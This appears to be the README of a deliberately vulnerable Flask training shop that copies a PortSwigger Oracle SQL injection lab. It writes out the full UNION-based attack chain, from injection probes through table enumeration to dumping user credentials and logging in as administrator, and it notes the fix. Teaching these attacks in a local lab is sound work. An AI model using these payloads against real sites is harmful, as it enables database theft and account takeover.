# Mortlake & Sons — vulnerable SQL injection training shop

A deliberately vulnerable e-commerce shop, modeled on the PortSwigger Web Security
Academy lab **"SQL injection attack, listing the database contents on Oracle"**
— but with original content, a different theme, and its own database.

**It binds to 127.0.0.1 only. It is intentionally vulnerable. Never expose it.**

## Run it

    cd ~/sqlishop
    ./run.sh              # http://127.0.0.1:5000
    PORT=8080 ./run.sh    # custom port
    ./run.sh --reset      # new database: NEW random users-table name & passwords

Stack: Flask + SQLite. The users table gets a **random name and random column
names on every `--reset`**, exactly like the PortSwigger lab instance — so each
round you must re-enumerate instead of reusing memorized names.

## The vulnerability

`GET /filter?category=...` — the category value is concatenated directly into:

    SELECT NAME, DESCRIPTION FROM PRODUCTS WHERE CATEGORY = '<input>'

Identical behavior to the lab:

| Probe | Result |
|---|---|
| `/filter?category=Grimoires` | 200, filtered products |
| `/filter?category=Grimoires'` | **500** (broken query → injection point) |
| `... ' ORDER BY 2--` | 200 |
| `... ' ORDER BY 3--` | **500** → query returns exactly 2 text columns |
| `... ' UNION SELECT 'a','b' FROM dual--` | extra row rendered → UNION works |

Results are reflected in the product table, so everything you SELECT is printed
on the page (in-band / UNION SQLi).

## Oracle compatibility layer

The backend is SQLite, but the app ships a compat layer so the **exact Oracle
payloads from the lab work verbatim**:

- table `dual` → `FROM dual` parses
- views `USER_TABLES`, `ALL_TABLES`, `USER_TAB_COLUMNS` → dictionary enumeration
- `||` string concatenation works natively

## The attack chain (exact statements)

All payloads go in the `category` parameter (URL-encode with `+` for spaces):

1. **Confirm injection**

       Grimoires'

   → 500. Then confirm 2 columns:

       Grimoires' ORDER BY 2--     (200)
       Grimoires' ORDER BY 3--     (500)

2. **UNION smoke test**

       Grimoires' UNION SELECT 'abc','def' FROM dual--

   → a product row "abc / def" appears.

3. **List tables**

       Grimoires' UNION SELECT table_name, 'x' FROM user_tables--

   → `PRODUCTS` and `USERS_XXXXXX` (six random uppercase chars — differs every reset)

4. **List the users table columns** (replace `USERS_XXXXXX` with yours)

       Grimoires' UNION SELECT column_name, 'x' FROM user_tab_columns WHERE table_name='USERS_XXXXXX'--

   → `USERNAME_YYYYYY`, `PASSWORD_ZZZZZZ`, `EMAIL`, `ID`

5. **Dump credentials** (replace table + column names with yours)

       Grimoires' UNION SELECT USERNAME_YYYYYY || ':' || PASSWORD_ZZZZZZ, 'x' FROM USERS_XXXXXX--

   → `administrator:<password>`, `walter:...`, `agatha:...`

6. **Victory** — log in at `/login` as `administrator` with the extracted
   password. `/my-account` then shows the congratulations panel with the flag:

       FLAG: you did it you hacked la main frame

## Files

- `app.py` — the whole app (routes, seed data, compat layer). The vulnerable
  line is marked with a `VULNERABLE` comment.
- `run.sh` — venv bootstrap + start.
- `shop.db` — created on first run; delete or `--reset` to re-seed.

## Learning notes

- The login form itself is **safe** (parameterized) — like the lab, the only
  path to the admin account is the injection point.
- Stacked queries are not possible here (`sqlite3.execute` runs one statement);
  the lab is the same — UNION is the vector.
- Real-world fix: parameterized queries everywhere, plus an allowlist for
  `category` since it is a fixed set of values.